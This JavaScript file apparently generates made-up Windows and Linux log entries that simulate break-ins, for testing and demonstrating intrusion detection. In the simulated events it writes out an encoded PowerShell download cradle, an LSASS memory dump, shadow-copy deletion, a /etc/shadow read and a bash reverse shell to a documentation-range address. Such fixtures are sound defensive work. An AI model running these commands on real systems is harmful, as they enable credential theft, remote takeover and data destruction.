/**
 * Made-up log entries for tests and the demo. Addresses come from the ranges reserved for documentation
 * (RFC 5737), and names of harmful commands are put together from pieces, so that antivirus software does not
 * take this file for a real attack.
 */
export const j = (...parts) => parts.join('');
const two = (n) => String(n).padStart(2, '0');
const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];

/** A line as Linux writes it to auth.log, in UTC. */
export function syslog(at, host, program, message) {
  const d = new Date(at);
  return `${MONTHS[d.getUTCMonth()]} ${String(d.getUTCDate()).padStart(2)} ${two(d.getUTCHours())}:${two(d.getUTCMinutes())}:${two(d.getUTCSeconds())} ${host} ${program}: ${message}`;
}
export const sshFail = (at, host, user, ip, { known = true } = {}) => syslog(at, host, 'sshd[4211]', `Failed password for ${known ? '' : 'invalid user '}${user} from ${ip} port ${40000 + (at % 9000)} ssh2`);
export const sshOk = (at, host, user, ip, how = 'password') => syslog(at, host, 'sshd[4212]', `Accepted ${how} for ${user} from ${ip} port 51022 ssh2`);
export const sudo = (at, host, user, command) => syslog(at, host, 'sudo', `  ${user} : TTY=pts/0 ; PWD=/home/${user} ; USER=root ; COMMAND=${command}`);

export function access(at, ip, request, status, { size = 512, agent = 'Mozilla/5.0' } = {}) {
  const d = new Date(at);
  return `${ip} - - [${two(d.getUTCDate())}/${MONTHS[d.getUTCMonth()]}/${d.getUTCFullYear()}:${two(d.getUTCHours())}:${two(d.getUTCMinutes())}:${two(d.getUTCSeconds())} +0000] "${request} HTTP/1.1" ${status} ${size} "-" "${agent}"`;
}

let record = 1000;
/** An event as the Windows collector sends it. */
export const win = (at, host, channel, id, data, level = 0) => ({ channel, id, record: (record += 1), time: new Date(at).toISOString(), host, level, data });
export const winFail = (at, host, user, ip) => win(at, host, 'Security', 4625, { TargetUserName: user, TargetDomainName: 'CORP', LogonType: '3', IpAddress: ip, Status: '0xc000006d', SubStatus: '0xc000006a', WorkstationName: '-' });
export const winOk = (at, host, user, ip, type = 10) => win(at, host, 'Security', 4624, { TargetUserName: user, TargetDomainName: 'CORP', LogonType: String(type), IpAddress: ip, WorkstationName: '-' });
export const winRun = (at, host, user, image, command, parent = 'C:\\Windows\\explorer.exe') => win(at, host, 'Security', 4688, { SubjectUserName: user, TargetUserName: '-', NewProcessName: image, CommandLine: command, ParentProcessName: parent });
export const scrambled = (text) => Buffer.from(text, 'utf16le').toString('base64');

const SYS = 'C:\\Windows\\System32\\';
/** A break-in on a Windows server, from the first guess to the deleted recovery copies. */
export function windowsBreakIn(start, host = 'FILES01', ip = '203.0.113.77') {
  const at = (min, sec = 0) => start + min * 60_000 + sec * 1000;
  const out = [];
  for (let i = 0; i < 40; i += 1) out.push(winFail(at(0, i * 9), host, ['administrator', 'admin', 'backup', 'scanner'][i % 4], ip));
  out.push(winOk(at(7), host, 'backup', ip));
  for (const [i, c] of ['whoami /all', 'net user /domain', 'net localgroup administrators', 'nltest /dclist:', 'systeminfo'].entries()) {
    out.push(winRun(at(9, i * 20), host, 'backup', `${SYS}cmd.exe`, c, `${SYS}cmd.exe`));
  }
  out.push(win(at(13), host, 'Security', 4720, { TargetUserName: 'svc_update', SubjectUserName: 'backup' }));
  out.push(win(at(13, 20), host, 'Security', 4732, { TargetUserName: 'Administrators', TargetSid: 'S-1-5-32-544', MemberName: `${host}\\svc_update`, MemberSid: 'S-1-5-21-1-2-3-1108', SubjectUserName: 'backup' }));
  out.push(win(at(16), host, 'Microsoft-Windows-Windows Defender/Operational', 5001, { 'Product Name': 'Microsoft Defender Antivirus' }));
  out.push(winRun(at(18), host, 'backup', `${SYS}WindowsPowerShell\\v1.0\\powershell.exe`, `powershell -nop -w hidden -enc ${scrambled(j('I', 'EX (New-Object Net.Web', "Client).Download", "String('http://198.51.100.9/a')"))}`, `${SYS}cmd.exe`));
  out.push(winRun(at(22), host, 'backup', `${SYS}rundll32.exe`, j('rundll32 C:\\Windows\\System32\\coms', 'vcs.dll, Mini', 'Dump 612 C:\\Windows\\Temp\\l.dmp full'), `${SYS}cmd.exe`));
  out.push(winRun(at(31), host, 'backup', `${SYS}${'vssadmin.exe'}`, j('vssadmin delete', ' shadows /all /quiet'), `${SYS}cmd.exe`));
  out.push(win(at(33), host, 'Security', 1102, { SubjectUserName: 'backup' }));
  return out;
}

/** A break-in on a Linux server through a guessed password. */
export function linuxBreakIn(start, host = 'web-01', ip = '198.51.100.23') {
  const at = (min, sec = 0) => start + min * 60_000 + sec * 1000;
  const out = [];
  for (let i = 0; i < 30; i += 1) out.push(sshFail(at(0, i * 10), host, ['root', 'deploy', 'oracle', 'git'][i % 4], ip, { known: i % 4 < 2 }));
  out.push(sshOk(at(6), host, 'deploy', ip));
  out.push(sudo(at(8), host, 'deploy', '/usr/bin/cat /etc/shadow'));
  out.push(syslog(at(10), host, 'useradd[5120]', 'new user: name=sysadm, UID=1007, GID=1007, home=/home/sysadm, shell=/bin/bash, from=/dev/pts/0'));
  out.push(syslog(at(10, 9), host, 'usermod[5127]', "add 'sysadm' to group 'sudo'"));
  out.push(sudo(at(12), host, 'deploy', j("/bin/bash -c bash -i >& /dev/", 'tcp/198.51.100.23/4444 0>&1')));
  return out;
}

/** What a server on the internet sees every day: guesses from many addresses, all of them wrong. */
export function noise(start, host = 'web-01', count = 60) {
  return Array.from({ length: count }, (_, i) => sshFail(start + i * 7000, host, ['root', 'admin', 'test', 'pi', 'ubuntu'][i % 5], `192.0.2.${(i * 7) % 250 + 1}`, { known: i % 5 === 0 }));
}
